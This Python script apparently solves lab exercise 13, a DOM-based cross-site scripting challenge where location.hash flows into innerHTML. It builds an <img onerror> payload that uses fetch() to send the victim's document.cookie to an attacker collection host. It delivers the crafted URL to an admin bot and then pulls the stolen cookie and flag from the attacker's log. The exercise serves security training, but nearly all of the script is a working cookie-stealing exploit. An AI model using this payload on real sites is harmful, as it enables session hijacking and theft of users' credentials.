"""13 DOM-based XSS: the sink is innerHTML, the source is location.hash."""
from urllib.parse import quote
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
page = requests.get(f"{BASE}/dom/welcome").text
step("Server response never contains our input. Read the JavaScript instead")
show("script", page[page.find("<script>"):page.find("</script>")], 400)
step("source = location.hash ; sink = innerHTML  -> <script> won't run via innerHTML, <img onerror> will")

payload = f"<img src=x onerror=\"fetch('{ATTACKER}/collect?c='+encodeURIComponent(document.cookie))\">"
victim_url = f"{BASE}/dom/welcome#{quote(payload)}"
show("victim url", victim_url)
show("bot", admin_bot("13", victim_url))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
